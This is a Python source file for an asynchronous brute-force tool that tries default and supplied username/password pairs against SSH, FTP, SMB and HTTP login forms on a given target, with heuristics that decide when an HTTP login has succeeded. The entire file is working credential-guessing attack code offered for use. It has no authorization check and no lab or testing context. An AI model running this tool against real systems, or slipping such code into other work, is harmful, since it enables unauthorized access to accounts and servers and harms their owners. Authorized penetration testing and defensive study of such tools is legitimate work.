"""Multi-protocol login brute-forcer: SSH, FTP, SMB, HTTP-Form.

Yields one attempt per line. HTTP-Form uses a template for reliable
success detection.
"""

import asyncio
from typing import AsyncIterator

import ftplib
import paramiko
import requests

DEFAULT_USERS = ["admin", "root", "user", "administrator", "test", "guest"]
DEFAULT_PASSWORDS = [
    "admin",
    "password",
    "123456",
    "root",
    "toor",
    "letmein",
    "qwerty",
    "guest",
    "test",
    "P@ssw0rd",
    "changeme",
    "12345678",
]


async def crack_login(
    target: str,
    service: str,
    port: int | None = None,
    users: list[str] | None = None,
    passwords: list[str] | None = None,
    url: str | None = None,
    template: dict | None = None,
) -> AsyncIterator[dict]:
    users = users or DEFAULT_USERS
    passwords = passwords or DEFAULT_PASSWORDS

    if port is None:
        port = {"ssh": 22, "ftp": 21, "smb": 445, "http": 80, "rdp": 3389}.get(
            service, 22
        )

    attempt = 0
    for user in users:
        for pwd in passwords:
            attempt += 1
            ok = False
            try:
                if service == "ssh":
                    ok = await _try_ssh(target, port, user, pwd)
                elif service == "ftp":
                    ok = await _try_ftp(target, port, user, pwd)
                elif service == "smb":
                    ok = await _try_smb(target, port, user, pwd)
                elif service == "http":
                    ok = await _try_http(
                        target, port, user, pwd, url=url, template=template
                    )
                else:
                    yield {
                        "attempt": attempt,
                        "username": user,
                        "password": pwd,
                        "success": False,
                        "error": f"Unsupported service: {service}",
                    }
                    return
            except Exception:
                ok = False

            yield {
                "attempt": attempt,
                "username": user,
                "password": pwd,
                "success": ok,
            }
            if ok:
                return


# ── Protocol implementations ─────────────────────────────────────


async def _try_ssh(host: str, port: int, user: str, pwd: str) -> bool:
    def _blocking():
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        try:
            client.connect(
                hostname=host,
                port=port,
                username=user,
                password=pwd,
                timeout=4,
                allow_agent=False,
                look_for_keys=False,
            )
            return True
        except paramiko.AuthenticationException:
            return False
        except Exception:
            return False
        finally:
            try:
                client.close()
            except Exception:
                pass

    return await asyncio.get_event_loop().run_in_executor(None, _blocking)


async def _try_ftp(host: str, port: int, user: str, pwd: str) -> bool:
    def _blocking():
        try:
            ftp = ftplib.FTP()
            ftp.connect(host, port, timeout=4)
            try:
                ftp.login(user, pwd)
                return True
            finally:
                try:
                    ftp.quit()
                except Exception:
                    pass
        except ftplib.error_perm:
            return False
        except Exception:
            return False

    return await asyncio.get_event_loop().run_in_executor(None, _blocking)


async def _try_smb(host: str, port: int, user: str, pwd: str) -> bool:
    try:
        import smbprotocol  # noqa: F401
    except ImportError:
        return False

    def _blocking():
        try:
            from smbprotocol.connection import Connection
            from smbprotocol.session import Session

            conn = Connection(uuid=None, server_name=host, port=port)
            conn.connect(timeout=4)
            session = Session(conn, username=user, password=pwd)
            session.connect()
            session.disconnect()
            conn.disconnect()
            return True
        except Exception:
            return False

    return await asyncio.get_event_loop().run_in_executor(None, _blocking)


async def _try_http(
    host: str,
    port: int,
    user: str,
    pwd: str,
    url: str | None = None,
    template: dict | None = None,
) -> bool:
    """HTTP form login.

    If template is provided, use it for field names + success detection.
    Otherwise, fall back to the improved heuristic (form-still-visible +
    keyword list).
    """

    def _blocking():
        login_url = url or f"http://{host}:{port}/login"
        if not login_url.startswith("http"):
            login_url = f"http://{login_url}"

        # Build POST data — template field names take priority
        if template:
            user_field = template.get("user_field") or "username"
            pass_field = template.get("pass_field") or "password"
            data = {user_field: user, pass_field: pwd}
        else:
            data = {
                "username": user,
                "password": pwd,
                "user": user,
                "pass": pwd,
                "email": user,
                "pwd": pwd,
            }

        try:
            r = requests.post(
                login_url,
                data=data,
                timeout=4,
                allow_redirects=False,
            )
        except Exception:
            return False

        # If NO template — improved heuristic
        if not template:
            if r.status_code >= 400:
                return False
            body = r.text.lower()
            bad = (
                "invalid",
                "incorrect",
                "failed",
                "wrong",
                "denied",
                "unauthorized",
                "try again",
                "not found",
                "does not exist",
                "no account",
                "mismatch",
                "rejected",
                "bad credentials",
                "login failed",
            )
            if any(k in body for k in bad):
                return False
            login_form_markers = (
                'type="password"',
                "type='password'",
                'name="password"',
                "name='password'",
                'name="username"',
                "name='username'",
            )
            if any(m in body for m in login_form_markers):
                return False
            return 200 <= r.status_code < 400

        # Template-based success detection
        success_type = (template.get("success_type") or "contains").lower()
        success_value = template.get("success_value") or ""

        if success_type == "status":
            # success_value is expected status code (e.g. "302")
            try:
                expected = int(success_value)
            except Exception:
                return False
            return r.status_code == expected

        if success_type == "redirect":
            # success_value is the URL/path the response should redirect to
            location = r.headers.get("Location", "")
            return success_value.lower() in location.lower()

        # Default: "contains" — success_value must appear in body
        body = r.text.lower()
        return success_value.lower() in body

    return await asyncio.get_event_loop().run_in_executor(None, _blocking)
